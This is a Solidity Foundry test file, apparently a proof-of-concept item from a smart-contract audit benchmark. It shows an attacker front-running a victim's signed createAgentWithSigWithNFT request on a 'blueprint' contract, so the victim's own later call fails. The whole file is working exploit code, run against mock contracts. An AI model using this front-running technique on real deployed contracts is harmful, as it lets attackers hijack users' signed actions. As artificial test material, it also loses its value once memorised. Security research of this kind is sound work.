// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_534_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        nft.mint(signer, 1);
        nft.mint(signer, 2);

        uint256 pk2 = 0xB0B;
        address signer2 = vm.addr(pk2);
        nft.mint(signer2, 10);

        bytes32 P = bytes32(uint256(1));
        bytes32 P2 = bytes32(uint256(2));
        string memory prop = "proposal";
        string memory url = "app.crestal.network";

        bytes memory sig = _sign(pk, P, prop, url);
        bytes memory sig2 = _sign(pk2, P2, prop, url);

        address attacker = address(0xBAD);
        _attacker(attacker);
        _victim(signer);
        _protocol(address(blueprint));

        bytes memory dataBefore = abi.encodeWithSelector(
            blueprint.createAgentWithSigWithNFT.selector, P2, prop, address(0), url, sig2, 10
        );
        vm.prank(signer2);
        bool okBefore = _probe("createAgentWithSigWithNFT", address(blueprint), dataBefore);
        assertTrue(okBefore, "before probe failed");

        vm.prank(attacker);
        blueprint.createAgentWithSigWithNFT(P, prop, address(0), url, sig, 1);

        bytes memory dataAfter = abi.encodeWithSelector(
            blueprint.createAgentWithSigWithNFT.selector, P, prop, address(0), url, sig, 2
        );
        vm.prank(signer);
        bool okAfter = _probe("createAgentWithSigWithNFT", address(blueprint), dataAfter);
        assertFalse(okAfter, "after probe succeeded");
    }

    function _sign(uint256 pk, bytes32 projectId, string memory prop, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}
